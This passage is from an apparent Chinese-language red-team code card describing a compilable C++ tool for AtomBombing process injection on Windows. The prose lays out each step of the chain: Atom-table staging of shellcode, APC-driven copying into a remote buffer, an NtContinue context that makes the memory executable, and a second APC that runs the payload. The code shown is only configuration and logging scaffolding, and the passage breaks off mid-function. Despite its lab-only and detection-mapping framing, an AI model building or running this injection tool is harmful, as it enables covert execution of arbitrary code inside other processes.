# Atom 表注入（R-C2X-150）

语言/运行时：C++17（MSVC x64，单文件；控制端程序） ｜ 平台与架构：Windows 10/11 x64（版本差异大，须逐版本核对） ｜ 依赖与版本：Windows SDK 10.0.22621、`kernel32.lib`、MSVC 19.3x（VS 2022 x64 工具集）、`ntdll.dll` 运行时导出解析 ｜ 前提与权限：仅已授权隔离靶场；对目标进程有 `PROCESS_VM_OPERATION`、`PROCESS_VM_WRITE`，对目标线程有 `THREAD_SET_CONTEXT`，验证另需只读句柄；目标至少有一个可进入可告警等待的线程（改保护分支需两个）；自备无 `0x0000` 宽字符的测试载荷 ｜ 动作：`GlobalAddAtomW(<ATOM_DATA>)` 探针写入与 `GlobalFindAtomW` 校验 → 载荷按 2 字节小端宽字符重排并按 `<CHUNK_CHARS>` 分块写 Atom 表（0xC000–0xFFFF）→ `OpenProcess(VM_OPERATION|VM_WRITE)` → `VirtualAllocEx(PAGE_READWRITE)` → `OpenThread(THREAD_SET_CONTEXT)` → 第一轮 `NtQueueApcThread(GlobalGetAtomNameW, atom, remoteBuf+off, chunkChars+1)` 把原子内容拷入远端 → 回读确认并删除原子 → APC `NtContinue` 远程上下文调 `NtProtectVirtualMemory` 改 `PAGE_EXECUTE_READ` → 第二轮 `NtQueueApcThread(remoteBuf,0,0,0)` 执行；`GlobalGetAtomTable` 未文档化枚举 ｜ 占位符：`<CONFIG_FILE>`、`<LOG_FILE>`、`<LOG_LEVEL>`、`<TARGET_PID>`、`<TARGET_TID>`、`<ATOM_DATA>`、`<CHUNK_CHARS>`、`<SHELLCODE_FILE>` ｜ 证据状态：文档核对

## 用途与边界

本卡是 R-C2X-150 的完整可编译 C++17 单文件实现，源文件保存为 `Atom表注入.cpp`（UTF-8 无 BOM）。程序在隔离靶场中演示 Atom 表注入（AtomBombing）的核心链路：用 `GlobalAddAtomW` 把测试载荷的 UTF-16 宽字符形态写入**会话全局 Atom 表**（`ATOM` 值落在 `0xC000–0xFFFF`），再用 `NtQueueApcThread` 排队两次 APC——第一次以 `GlobalGetAtomNameW` 为生产例程，把原子内容从 Atom 表拷入目标进程的远端 `PAGE_READWRITE` 缓冲；第二次把 `remoteBuf` 当例程直接执行。由于清单要求远端只先分配 RW，本卡在两次 APC 之间以 `NtContinue` 远程上下文调用 `NtProtectVirtualMemory` 把目标页改为 `PAGE_EXECUTE_READ`。

用途是让防守方与学习者读懂该机制的组成、每个 API 的参数位映射、内部约束与可观测点；程序只操作自建或明确授权的测试进程，只读取自备测试载荷 `<SHELLCODE_FILE>`，不连接网络、不写持久化、不释放真实恶意代码、不写真实地址与凭据。`GlobalGetAtomTable` 是未文档化导出，签名与可用性随 Windows 版本变化；`NtQueueApcThread`、`NtProtectVirtualMemory`、`NtContinue`、`RtlExitUserThread` 为 `ntdll.dll` 运行时解析的导出。**较新 Windows 版本上该链路（尤其 APC 改保护与跨进程系统 DLL 基址共享假设）的可行性明显下降，适用范围变窄**；本卡按目标版本实测前一律以文档核对对待，不写成靶场实测。

配置注入、JSON Lines 日志、退出码与占位符写法按 [代码卡组装公共约定](../../../../项目文档/代码卡组装/公共约定.md)（R-C2X-D02）；卡头、代码单元与收尾四节按 [数据契约](../../../../项目文档/数据契约.md)「代码卡」；写法与注释按 [写作规范](../../../../项目文档/写作规范.md)。机制对照链到 [进程注入家族检测映射](../../../检测响应/内存与执行环境/进程注入家族/检测映射.md)、[进程注入家族机制与源码拆解](../../../检测响应/内存与执行环境/进程注入家族/机制与源码拆解.md) 与 [T1055 进程注入子技术对照与关键命令注释](../../../检测响应/内存驻留与进程执行/T1055-进程注入子技术对照与关键命令注释.md)；目录导航见 [代码卡 README](README.md)。

### 调用链关键约定与易错点

1. **会话全局 Atom 表与编号区间**。`GlobalAddAtomW` 写入的是会话级全局 Atom 表（`Global*` 系列，区别于进程级的 `AddAtomW`），字符串原子编号位于 `0xC000–0xFFFF`，表项有引用计数，同一字符串重复添加会得到同一 `ATOM` 且计数递增。表容量有限，耗尽或输入非法时 `GlobalAddAtomW` 返回 `0`（而非抛出 Win32 错误语义；`GetLastError` 仅作辅助）；本卡失败分支按 `E_INTERNAL`（退出码 2）终止。跨进程可见意味着会话内其他进程也能枚举到本卡写入的原子，检测方与测试者都应知道这一点。
2. **单原子 255 宽字符与 NUL 约束**。一个原子字符串最多 255 个宽字符（约 510 字节），且是 NUL 结尾字符串，**不能包含 `0x0000` 宽字符**。本卡把测试载荷按小端两字节打包为 16 位宽字符单元，按 `<CHUNK_CHARS>`（1–255）切块；只要任一单元等于 `0x0000` 即判 `E_VERIFY`（退出码 3）拒绝写入，不静默丢弃或改写字节（要消除零字需目标端解码桩，超出本卡范围）。`GlobalGetAtomNameW(atom, buf, size)` 会写回 `size-1` 个宽字符并在末尾补一个 NUL 宽字符（2 字节）：多块顺序写入同一远端缓冲时，每块末尾的 NUL 正好落在下一块起点并被下一块覆盖，最后一块的 NUL 落在预留的 2 字节尾部，因此远端分配按 `payload + 2` 再 16 字节对齐；`size` 传 `块字符数 + 1` 才能完整拷出整块并让 API 追加终止符。
3. **枚举与校验接口**。`GlobalFindAtomW` 可核对已写入的字符串原子；`GlobalGetAtomTable` 未文档化，常见形态为 `(起始 ATOM, 条目数, ATOM 数组, 输出条目数)`，随版本可能缺失或签名变化，本卡先按 `0xC000–0xFFFF` 共 16384 槽枚举，再用 `GlobalGetAtomNameW` 过滤出字符串原子，只记录 ATOM 值与名称长度、不复制其他程序内容；导出缺失时记 `WARN` 跳过，不作为致命错误。
4. **进程/线程句柄与最小权限**。清单要求 `OpenProcess(PROCESS_VM_OPERATION + PROCESS_VM_WRITE)`、`OpenThread(THREAD_SET_CONTEXT)`、`VirtualAllocEx(PAGE_READWRITE)`。本卡严格保持主进程句柄掩码为 `0x28`、线程句柄为 `THREAD_SET_CONTEXT|SYNCHRONIZE`（`SYNCHRONIZE` 仅用于等待改保护线程退出）；另外打开的 `PROCESS_VM_READ|PROCESS_QUERY_INFORMATION` 只读句柄仅用于回读远端缓冲与 `VirtualQueryEx` 核对保护，属于第二类可观测访问，可用 `--no-verify` 关闭。不申请 `PROCESS_CREATE_THREAD`，也不在本地直接 `WriteProcessMemory` 写载荷——载荷字节只经 Atom 表与 APC 拷贝进入目标。
5. **`PKNORMAL_ROUTINE` 参数位与 `rcx/rdx/r8` 映射**。`NtQueueApcThread(hThread, routine, arg1, arg2, arg3)` 投递到 x64 用户 APC 例程时，`NormalContext = arg1 → rcx`、`SystemArgument1 = arg2 → rdx`、`SystemArgument2 = arg3 → r8`。第一轮把例程设为 `kernel32!GlobalGetAtomNameW`，三个参数依次为 `(ATOM)atom`、`remoteBuf+offset`、`chunkChars+1`，恰好与 `GlobalGetAtomNameW(atom, lpBuffer, nSize)` 的参数位吻合；其返回值 `UINT` 被 APC 派发路径忽略，不作为 NTSTATUS 检查。第二轮例程设为 `remoteBuf`，三个参数为 0，载荷入口看到 `rcx=rdx=r8=0`。目标线程须在排队后进入可告警等待（`WaitForSingleObjectEx`、`SleepEx`、`MsgWaitForMultipleObjectsEx` 等），否则 APC 一直挂起。
6. **RW → RX 的改保护分支**。`VirtualAllocEx` 只给 `PAGE_READWRITE` 时，`remoteBuf` 不能直接执行。`NtQueueApcThread` 只能传 3 个参数，而 `NtProtectVirtualMemory(ProcessHandle, *BaseAddress, *RegionSize, NewProtect, *OldProtect)` 需要 5 个参数；本卡把参数槽、一个完整 `CONTEXT` 与伪造栈写入远端数据区，再排队 APC 调 `ntdll!NtContinue(&remoteContext)`，由它恢复寄存器后直接进入 `NtProtectVirtualMemory`（`rcx=-1` 当前进程、`rdx=&base`、`r8=&size`、`r9=PAGE_EXECUTE_READ`、`[rsp+0x28]=&OldProtect`），返回地址设为 `ntdll!RtlExitUserThread`，该线程改保护返回后自行退出，因此执行 APC 必须排到目标进程的**另一个**线程；只有一个线程时本卡以 `E_NOT_FOUND` 退出。`NtContinue` 远程上下文、用户栈伪造与系统 DLL 跨进程同基址（同机同会话共享映射）假设都受 CFG/CET/ACG 与版本差异影响，**未实测**，需按目标版本核对；若仅需改保护，也更简单的本地 `VirtualProtectEx` 可替代（本卡为覆盖清单链路不采用）。
7. **失败分支与版本差异**。`GlobalAddAtomW` 返回 0（表项耗尽/参数非法）、宽字符单元含 `0x0000`、目标进程不存在或无任何线程、无第二个线程、`OpenProcess`/`OpenThread` 被拒、`VirtualAllocEx`/`WriteProcessMemory` 被拒、`NtQueueApcThread` 返回非成功状态、目标线程未在 3 秒窗口进入可告警等待导致回读超时、改保护后页仍不可执行，均为显式退出分支（见退出码表）。较新 Windows 上内核与安全软件对 Atom 表操作审计、跨进程 APC 与 APC 例程地址的遥测更完整，AtomBombing 的隐蔽性下降；写卡时以 `T1055`（Process Injection，AtomBombing 无独立子技术）与 `T1055.004`（Asynchronous Procedure Call）回填 ATT&CK ID，并链接库内检测映射。

## 配置、占位符与日志

本卡用到的 D02 占位符（`<TARGET_TID>`、`<ATOM_DATA>`、`<CHUNK_CHARS>` 为 D02 第 2 节未列出的卡内占位符，按相同四层规则注入，字段名、环境变量与编译宏如下；`<TARGET_TID>` 的 0 表示自动取目标线程列表第一条）：

| 占位符 | 类型与默认值（D02） | JSON 字段 | 环境变量 | 编译期宏 | 本卡用途 |
| --- | --- | --- | --- | --- | --- |
| `<CONFIG_FILE>` | path，默认 `./cskf.json`；`--config` > `CSKF_CONFIG` > `CSKF_CONFIG_DEFAULT`；显式指定但不存在退出 1 | —（入口，不在 JSON 内） | `CSKF_CONFIG` | `CSKF_CONFIG_DEFAULT` | 可选 JSON 配置；≤1 MiB，UTF-8 无 BOM，顶层须为对象 |
| `<LOG_FILE>` | path，默认 `./cskf.jsonl` | `log_file` | `CSKF_LOG_FILE` | `CSKF_LOG_FILE_DEFAULT` | JSON Lines 日志追加写目标 |
| `<LOG_LEVEL>` | enum，默认 `INFO` | `log_level` | `CSKF_LOG_LEVEL` | `CSKF_LOG_LEVEL_DEFAULT` | 日志过滤级别，低于该级别不写 |
| `<TARGET_PID>` | uint32，默认 `1234`；正整数，避开 PID 4 | `target_pid` | `CSKF_TARGET_PID` | `CSKF_TARGET_PID_DEFAULT` | 被注入测试进程；主句柄仅 `VM_OPERATION|VM_WRITE` |
| `<TARGET_TID>` | uint32，默认 `0`（0=自动选目标线程）；非 0 时须属于目标进程 | `target_tid` | `CSKF_TARGET_TID` | `CSKF_TARGET_TID_DEFAULT` | 承载拷贝与改保护 APC 的线程；执行 APC 用另一线程 |
| `<SHELLCODE_FILE>` | path，默认 `./payload/shellcode.bin`；1 B–16 MiB 原始字节 | `shellcode_file` | `CSKF_SHELLCODE_FILE` | `CSKF_SHELLCODE_FILE_DEFAULT` | 自备测试载荷；宽字符形态不得含 `0x0000` |
| `<CHUNK_CHARS>` | uint32，默认 `200`；1–255 宽字符 | `chunk_chars` | `CSKF_CHUNK_CHARS` | `CSKF_CHUNK_CHARS_DEFAULT` | 每块原子承载的宽字符数（≤255，约 510 字节） |
| `<ATOM_DATA>` | string，默认 `cskf-lab-atom-probe`；1–255 宽字符、无 NUL | `atom_data` | `CSKF_ATOM_DATA` | `CSKF_ATOM_DATA_DEFAULT` | 探针原子内容：写入、`GlobalFindAtomW` 校验后删除 |

本卡自有程序选项（命令行专有）：`--selftest`（只读载荷与原子约束自检）、`--enumerate`（只读枚举当前会话 Atom 表区间）、`--no-verify`（不打开只读验证句柄，跳过回读与页保护确认）、`--help`。合并顺序：命令行 > `CSKF_*` 环境变量 > JSON 字段 > 编译期默认宏。默认配置文件不存在跳过文件层；显式 `--config` 或 `CSKF_CONFIG` 不存在退出 1（拒绝访问退出 4）；JSON 语法/BOM/非 UTF-8/重复键/顶层非对象/超 1 MiB 退出 3（`E_JSON`）；已知字段类型不符退出 3（`E_VERIFY`）；数值越界、`<LOG_LEVEL>` 非枚举、`<ATOM_DATA>` 长度非法退出 1（`E_ARG`）。

隔离靶场 `cskf.json` 示例（仅本卡字段）：

```json
{
  "log_file": "./cskf.jsonl",
  "log_level": "INFO",
  "target_pid": 1234,
  "target_tid": 0,
  "shellcode_file": "./payload/shellcode.bin",
  "chunk_chars": 200,
  "atom_data": "cskf-lab-atom-probe"
}
```
条件：仅在隔离靶场临时目录使用；`target_pid` 用 `Get-Process -Id <TARGET_PID>` 或任务管理器确认为自建测试进程，`shellcode_file` 只指向自备测试载荷，不含真实恶意代码、凭据与主机信息，测试后删除，不提交入库。
检测/噪声：读取配置文件不产生目标侧改动；`config.loaded` 只记合并后的级别、块长、探针长度与模式标记，不打印配置内容、载荷字节、目标地址或原子内容。

`stderr` 或 `<LOG_FILE>` 上的日志按 D02 第 4 节输出 JSON Lines，不新增扩展字段：固定字段 `ts`（RFC 3339 UTC 毫秒带 `Z`）、`level`、`component`（固定 `atomlab`）、`event`、`session_id`（空串）、`task_id`（空串）、`rc`（0–4）、`msg`（单行 ≤256 字符），可选 `err`、`bytes`、`duration_ms`。事件名：`config.loaded`、`fatal`、`selftest.begin`、`selftest.ok`、`atom.enumerate.begin`、`atom.enumerate.ok`、`atom.enumerate.unsupported`、`atom.probe.ok`、`atom.probe.deleted`、`atom.added`、`atom.add.fail`、`atom.delete.warn`、`atom.deleted`、`remote.alloc`、`apc.copy.queued`、`apc.copy.verified`、`apc.copy.unverified`、`apc.copy.timeout`、`remote.protect.queued`、`remote.protect.done`、`remote.protect.timeout`、`remote.protect.failed`、`remote.protect.unverified`、`apc.execute.queued`、`apc.fail`、`verify.unavailable`、`done`。

一条虚构的成功流程日志示例（时间戳与事件为示意值，不是实测输出；多块载荷会有多条 `atom.added`/`apc.copy.queued`）：

```jsonl
{"ts":"2026-12-22T08:00:00.123Z","level":"INFO","component":"atomlab","event":"config.loaded","session_id":"","task_id":"","rc":0,"msg":"config loaded: log_level=INFO chunk_chars=200 atom_data_len=19 selftest=0"}
{"ts":"2026-12-22T08:00:00.125Z","level":"INFO","component":"atomlab","event":"atom.probe.ok","session_id":"","task_id":"","rc":0,"msg":"probe atom written and GlobalFindAtomW verified"}
{"ts":"2026-12-22T08:00:00.130Z","level":"INFO","component":"atomlab","event":"remote.alloc","session_id":"","task_id":"","rc":0,"msg":"remote PAGE_READWRITE buffer allocated","bytes":4112}
{"ts":"2026-12-22T08:00:00.133Z","level":"INFO","component":"atomlab","event":"atom.added","session_id":"","task_id":"","rc":0,"msg":"chunk=0 atom=0xC001 chars=200","bytes":400}
{"ts":"2026-12-22T08:00:00.135Z","level":"INFO","component":"atomlab","event":"apc.copy.queued","session_id":"","task_id":"","rc":0,"msg":"chunk=0 chars=200 offset=0","bytes":400}
{"ts":"2026-12-22T08:00:00.210Z","level":"INFO","component":"atomlab","event":"apc.copy.verified","session_id":"","task_id":"","rc":0,"msg":"remote buffer matches shellcode bytes","bytes":400}
{"ts":"2026-12-22T08:00:00.215Z","level":"INFO","component":"atomlab","event":"atom.deleted","session_id":"","task_id":"","rc":0,"msg":"payload atoms deleted: 1"}
{"ts":"2026-12-22T08:00:00.220Z","level":"INFO","component":"atomlab","event":"remote.protect.queued","session_id":"","task_id":"","rc":0,"msg":"APC NtContinue -> NtProtectVirtualMemory(PAGE_EXECUTE_READ)"}
{"ts":"2026-12-22T08:00:00.240Z","level":"INFO","component":"atomlab","event":"remote.protect.done","session_id":"","task_id":"","rc":0,"msg":"remote page protection updated","bytes":4112}
{"ts":"2026-12-22T08:00:00.245Z","level":"INFO","component":"atomlab","event":"apc.execute.queued","session_id":"","task_id":"","rc":0,"msg":"second APC jump to remoteBuf"}
{"ts":"2026-12-22T08:00:00.750Z","level":"INFO","component":"atomlab","event":"done","session_id":"","task_id":"","rc":0,"msg":"atom chain completed: atoms deleted, payload APC queued","bytes":400}
```
条件：仅在已授权隔离靶场运行；日志文件由调用方放在受控临时目录并限制为当前用户可读写，用完删除，不提交入库；每行一个完整 JSON 对象，可用 `jq -c .` 校验；无只读句柄时出现 `verify.unavailable`/`apc.copy.unverified`/`remote.protect.unverified` 告警属预期。
检测/噪声：日志为本程序自产记录，不是系统遥测；`msg` 只含阶段、块号、ATOM 值、字符数与结果，不含载荷字节、原子内容或内存地址。

| 退出码 | 短码 | 触发场景（本卡程序实际返回） |
| --- | --- | --- |
| 0 | `E_OK` | `--help`；`--selftest` 成功；`--enumerate` 成功；探针、分块写入、APC 拷贝回读、改保护、执行 APC 排队全部完成 |
| 1 | `E_ARG` / `E_NOT_FOUND` | 未知参数或缺值；数值/枚举/路径/`<ATOM_DATA>` 长度非法；`<TARGET_PID>` 为 0 或 4；显式配置文件不存在（`E_ARG`）；载荷文件不存在（`E_NOT_FOUND`）；目标进程无任何线程或没有第二个线程（`E_NOT_FOUND`） |
| 2 | `E_INTERNAL` / `E_TIMEOUT` | `GlobalAddAtomW` 返回 0（表项耗尽或输入非法）；`OpenProcess`/`VirtualAllocEx`/`WriteProcessMemory`/`CreateToolhelp32Snapshot`/`OpenThread` 非权限错误；`NtQueueApcThread` 返回非 `STATUS_ACCESS_DENIED` 的失败状态；回读或改保护线程 3 秒窗口超时（`E_TIMEOUT`）；未预期 C++ 异常 |
| 3 | `E_JSON` / `E_VERIFY` | JSON 语法/BOM/非 UTF-8/重复键/顶层非对象/空文件/超 1 MiB（`E_JSON`）；已知字段类型不符、载荷为空或超 16 MiB、含 `0x0000` 宽字符单元、`GlobalFindAtomW`/回读内容不符、`ntdll` 必需导出缺失、改保护后页仍不可执行（`E_VERIFY`） |
| 4 | `E_PERM` | 配置文件或日志文件被拒；`OpenProcess`（`VM_OPERATION|VM_WRITE`）被拒；`OpenThread(THREAD_SET_CONTEXT)` 被拒；`VirtualAllocEx`/`WriteProcessMemory` 被拒；`NtQueueApcThread` 返回 `STATUS_ACCESS_DENIED`（`0xC0000022`） |

构建：`cl /nologo /EHsc /std:c++17 /utf-8 /W3 /O2 /D_CRT_SECURE_NO_WARNINGS Atom表注入.cpp kernel32.lib`（MSVC 19.3x 及以上，VS 2022 x64 开发人员命令提示符；Windows SDK 10.0.22621；输出 `Atom表注入.exe` 与 `.obj` 不提交入库，源码文件保存为 UTF-8 无 BOM）

校验：`Atom表注入.exe --selftest`（按四层配置读取并校验 `<SHELLCODE_FILE>` 的分块与宽字符约束，向 `stdout` 输出 `selftest ok: bytes=... chunks=... chunk_chars=... atom_data_chars=... no_write=1` 并退出 0；不打开目标进程、不写 Atom 表、不排 APC；`--enumerate` 可另做只读 Atom 表区间盘点）

## 代码单元

源码按职责分为 15 段，下方每段依次给出解析、代码块与条件/检测说明；各段按源码顺序拼合（去掉各块首行的段标注注释）即得 `Atom表注入.cpp`，匿名命名空间在第 14 段末尾闭合，`main` 位于第 15 段。

### 1. 文件头、编译开关、常量、错误类型与选项结构

本段给出 `Atom表注入.cpp` 的编译前提、头文件集合、编译期默认宏、全局上限常量、`CardError` 错误类型（携带 D02 退出码与短码）、日志全局状态以及 `Options` 最终参数结构；后续各段的函数都位于同一匿名命名空间内，`main` 在命名空间外。

```cpp
// Atom表注入.cpp 第 1/15 段：文件头、编译开关、常量、错误类型与选项结构
// Atom 表注入（AtomBombing 教学演示）—— R-C2X-150；仅已授权隔离靶场与自建测试目标进程使用。
// 用途：把自备测试载荷按 UTF-16 宽字符约束打包并写入会话全局 Atom 表，
//       经 NtQueueApcThread 排队 GlobalGetAtomNameW 把原子内容拷入远端 RW 缓冲，
//       经导出的 NtProtectVirtualMemory 改可执行后第二次 APC 执行；不连接网络。
// 输入：D02 四层配置（--config/CSKF_* 环境变量/cskf.json/编译期默认宏）与 --selftest/--enumerate。
// 输出：stderr 或 <LOG_FILE> 上的 JSON Lines 日志，--selftest/--enumerate 的 stdout 摘要；退出码 0–4。
// 依赖：Windows SDK 10.0.22621、kernel32.lib、MSVC 19.3x x64；ntdll 导出运行时 GetProcAddress 解析。
#define WIN32_LEAN_AND_MEAN
#define NOMINMAX
#ifndef _WIN32_WINNT
#define _WIN32_WINNT 0x0A00  // 目标基线 Windows 10/11 x64
#endif
#include <windows.h>
#include <tlhelp32.h>
#include <cstddef>
#include <cstdint>
#include <cstdio>
#include <cstdlib>
#include <cstring>
#include <ctime>
#include <cctype>
#include <exception>
#include <string>
#include <utility>
#include <vector>

namespace {

// 编译期默认宏（D02 第 2、6 节）：仅隔离靶场默认值，命令行/环境变量/JSON 均可覆盖。
#ifndef CSKF_CONFIG_DEFAULT
#define CSKF_CONFIG_DEFAULT "./cskf.json"
#endif
#ifndef CSKF_LOG_FILE_DEFAULT
#define CSKF_LOG_FILE_DEFAULT "./cskf.jsonl"
#endif
#ifndef CSKF_LOG_LEVEL_DEFAULT
#define CSKF_LOG_LEVEL_DEFAULT "INFO"
#endif
#ifndef CSKF_TARGET_PID_DEFAULT
#define CSKF_TARGET_PID_DEFAULT 1234
#endif
#ifndef CSKF_TARGET_TID_DEFAULT
#define CSKF_TARGET_TID_DEFAULT 0
#endif
#ifndef CSKF_SHELLCODE_FILE_DEFAULT
#define CSKF_SHELLCODE_FILE_DEFAULT "./payload/shellcode.bin"
#endif
#ifndef CSKF_CHUNK_CHARS_DEFAULT
#define CSKF_CHUNK_CHARS_DEFAULT 200
#endif
#ifndef CSKF_ATOM_DATA_DEFAULT
#define CSKF_ATOM_DATA_DEFAULT "cskf-lab-atom-probe"
#endif

// 上限常量：配置 1 MiB（D02）、载荷 16 MiB（D02）、单原子最多 255 个宽字符、Atom 区间 0xC000–0xFFFF。
constexpr size_t kMaxConfigBytes = 1048576;
constexpr size_t kMaxShellcodeBytes = 16u * 1024u * 1024u;
constexpr size_t kMaxAtomChars = 255;
constexpr ATOM kAtomRangeStart = 0xC000;
constexpr DWORD kAtomRangeCount = 0x4000;   // 0xC000–0xFFFF 共 16384 个槽位
constexpr DWORD kApcVerifyTimeoutMs = 3000; // 回读远端缓冲与等待改保护线程的窗口
constexpr DWORD kExecSettleMs = 500;        // 排队执行 APC 后的观察等待

// CardError：携带 D02 退出码（0–4）与错误短码，main 统一转成 fatal 日志与进程退出码。
struct CardError {
    int code;
    const char* shortCode;
    std::string detail;
    CardError(int c, const char* s, std::string d) : code(c), shortCode(s), detail(std::move(d)) {}
};

// 日志级别枚举与全局日志状态；g_logLevel 按 <LOG_LEVEL> 过滤，g_logFile 为空时写 stderr。
enum LogLevel { kLogDebug = 0, kLogInfo = 1, kLogWarn = 2, kLogError = 3 };
int g_logLevel = kLogInfo;
FILE* g_logFile = nullptr;

// Options：合并四层配置后的最终参数；hasXxx 标记命令行是否显式给出该字段。
struct Options {
    bool help = false, selftest = false, enumerateAtoms = false, noVerify = false;
    bool explicitConfig = false;
    bool hasLogFile = false, hasLogLevel = false, hasShellcode = false, hasAtomData = false;
    bool hasPid = false, hasTid = false, hasChunk = false;
    std::string configPath;
    std::string logFile = CSKF_LOG_FILE_DEFAULT, logLevel = CSKF_LOG_LEVEL_DEFAULT;
    std::string shellcodeFile = CSKF_SHELLCODE_FILE_DEFAULT, atomData = CSKF_ATOM_DATA_DEFAULT;
    DWORD targetPid = CSKF_TARGET_PID_DEFAULT, targetTid = CSKF_TARGET_TID_DEFAULT;
    DWORD chunkChars = CSKF_CHUNK_CHARS_DEFAULT;
};
```

条件：见卡头前提；本段只有声明与常量定义，不执行系统调用。
检测/噪声：无独立行为，随主流程（配置加载与 Atom 链路）触发。

### 2. JSON 转义、UTC 毫秒时间戳与 JSON Lines 日志

本段实现日志基础设施：级别名与枚举互转、`msg`/`err` 的 JSON 字符串转义、RFC 3339 UTC 毫秒时间戳，以及按 D02 第 4 节固定字段输出单行 JSON 对象的 `emitLog`。日志写到 `<LOG_FILE>` 句柄（为空则写 `stderr`），`level` 低于全局阈值时直接丢弃。

```cpp
// Atom表注入.cpp 第 2/15 段：JSON 转义、UTC 毫秒时间戳与 JSON Lines 日志
// levelFromName：把 DEBUG/INFO/WARN/ERROR 映射为内部枚举；无法识别返回 -1，由配置校验转 E_ARG。
int levelFromName(const std::string& s) {
    if (s == "DEBUG") return kLogDebug;
    if (s == "INFO") return kLogInfo;
    if (s == "WARN") return kLogWarn;
    if (s == "ERROR") return kLogError;
    return -1;
}
// levelName：把内部枚举转回 D02 规定的日志级别字符串，越界值兜底为 ERROR。
const char* levelName(int lv) {
    static const char* names[] = { "DEBUG", "INFO", "WARN", "ERROR" };
    return (lv >= 0 && lv <= 3) ? names[lv] : "ERROR";
}
// jsonEscape：转义引号、反斜杠与 ASCII 控制字符，保证单行 JSON 不被 msg/err 内容破坏。
std::string jsonEscape(const std::string& in) {
    std::string out;
    out.reserve(in.size() + 8);
    static const char* hex = "0123456789abcdef";
    for (unsigned char c : in) {
        // 常见控制字符用短转义，其余 <0x20 用 \u00XX；非 ASCII 字节原样保留（配置与 msg 为 UTF-8）
        switch (c) {
            case '"': out += "\\\""; break;
            case '\\': out += "\\\\"; break;
            case '\b': out += "\\b"; break;
            case '\f': out += "\\f"; break;
            case '\n': out += "\\n"; break;
            case '\r': out += "\\r"; break;
            case '\t': out += "\\t"; break;
            default:
                if (c < 0x20) {
                    out += "\\u00";
                    out.push_back(hex[(c >> 4) & 0xF]);
                    out.push_back(hex[c & 0xF]);
                } else {
                    out.push_back(static_cast<char>(c));
                }
        }
    }
    return out;
}
// utcStamp：按 RFC 3339 输出 UTC 毫秒时间戳（YYYY-MM-DDTHH:MM:SS.mmmZ），不取本地时区。
std::string utcStamp() {
    SYSTEMTIME st{};
    GetSystemTime(&st);
    char buf[40];
    snprintf(buf, sizeof(buf), "%04u-%02u-%02uT%02u:%02u:%02u.%03uZ",
             (unsigned)st.wYear, (unsigned)st.wMonth, (unsigned)st.wDay,
             (unsigned)st.wHour, (unsigned)st.wMinute, (unsigned)st.wSecond,
             (unsigned)st.wMilliseconds);
    return std::string(buf);
}
// emitLog：按 D02 第 4 节固定字段写一条 JSON Lines；level 低于 g_logLevel 时直接返回。
// 可选字段 err/bytes/duration_ms 仅在调用方提供时追加，不写 null；msg 截断到 256 字节以内。
void emitLog(int level, const char* event, int rc, const std::string& msg, const char* err = nullptr,
             long long bytes = -1, long long durationMs = -1) {
    if (level < g_logLevel) return;
    std::string m = msg.size() > 256 ? msg.substr(0, 256) : msg;
    std::string line = "{\"ts\":\"" + utcStamp() + "\",\"level\":\"" + levelName(level) +
        "\",\"component\":\"atomlab\",\"event\":\"" + jsonEscape(event) +
        "\",\"session_id\":\"\",\"task_id\":\"\",\"rc\":" + std::to_string(rc) +
        ",\"msg\":\"" + jsonEscape(m) + "\"";
    if (err) line += ",\"err\":\"" + jsonEscape(err) + "\"";
    if (bytes >= 0) line += ",\"bytes\":" + std::to_string(bytes);
    if (durationMs >= 0) line += ",\"duration_ms\":" + std::to_string(durationMs);
    line += "}";
    // 日志句柄未开（--help 或打开失败前）时退回 stderr，保证错误不丢
    FILE* fp = g_logFile ? g_logFile : stderr;
    fwrite(line.data(), 1, line.size(), fp);
    fputc('\n', fp);
    fflush(fp);
}
// closeLog：进程退出前关闭日志文件句柄，不重复关闭 stderr。
void closeLog() {
    if (g_logFile) {
        fclose(g_logFile);
        g_logFile = nullptr;
    }
}
```

条件：见卡头前提；`emitLog` 不依赖配置阶段；若 `<LOG_FILE>` 未能打开，`main` 的 `fatal` 日志退回 `stderr` 输出。
检测/噪声：无独立系统行为，仅本地日志写入；日志不输出载荷字节、原子内容、远端地址或句柄值。

### 3. UTF-8 校验与文件读取

本段提供路径转换 `toWide`、严格 UTF-8 校验 `utf8Valid` 与 `readFileBytes`。文件读取用 `CreateFileW`，分别按不同错误分类：文件不存在返回 `false` 由调用方决定语义，拒绝访问抛 `E_PERM`（4），超限抛调用方指定的 `overCode`/`overShort`，其他读错误抛 `E_INTERNAL`（2）。

```cpp
// Atom表注入.cpp 第 3/15 段：UTF-8 校验与文件读取
// toWide：把 UTF-8 路径转为 UTF-16，供 CreateFileW 使用；空串或转换失败返回空。
std::wstring toWide(const std::string& s) {
    if (s.empty()) return L"";
    int n = MultiByteToWideChar(CP_UTF8, MB_ERR_INVALID_CHARS, s.data(), (int)s.size(), nullptr, 0);
    if (n <= 0) return L"";
    std::wstring w((size_t)n, L'\0');
    MultiByteToWideChar(CP_UTF8, MB_ERR_INVALID_CHARS, s.data(), (int)s.size(), &w[0], n);
    return w;
}
// utf8Valid：严格校验 UTF-8 字节序列（拒绝过长编码、代理区码点与 >0x10FFFF），用于配置文本。
bool utf8Valid(const std::string& s) {
    size_t i = 0, n = s.size();
    while (i < n) {
        unsigned char c = (unsigned char)s[i];
        // ASCII 快路径：单字节直接前进
        if (c < 0x80) { ++i; continue; }
        int extra = 0;
        uint32_t cp = 0;
        if ((c & 0xE0) == 0xC0) { extra = 1; cp = c & 0x1F; }
        else if ((c & 0xF0) == 0xE0) { extra = 2; cp = c & 0x0F; }
        else if ((c & 0xF8) == 0xF0) { extra = 3; cp = c & 0x07; }
        else return false;  // 非法首字节（含 0x80–0xBF 续字节与 0xF8 以上）
        if (i + (size_t)extra >= n) return false;      // 尾部续字节不足
        for (int k = 1; k <= extra; ++k) {
            unsigned char cc = (unsigned char)s[i + (size_t)k];
            if ((cc & 0xC0) != 0x80) return false;     // 续字节须为 10xxxxxx
            cp = (cp << 6) | (cc & 0x3F);
        }
        // 过长编码、UTF-16 代理区与超出 Unicode 上限一律拒绝
        if ((extra == 1 && cp < 0x80) || (extra == 2 && cp < 0x800) || (extra == 3 && cp < 0x10000)) return false;
        if (cp >= 0xD800 && cp <= 0xDFFF) return false;
        if (cp > 0x10FFFF) return false;
        i += (size_t)extra + 1;
    }
    return true;
}
// readFileBytes：读取整个文件到 out；不存在返回 false；拒绝访问抛 E_PERM(4)，
// 超过 maxBytes 抛 (overCode, overShort)，其他 I/O 错误抛 E_INTERNAL(2)。
bool readFileBytes(const std::string& path, size_t maxBytes, std::vector<BYTE>& out,
                   int overCode, const char* overShort, const char* what) {
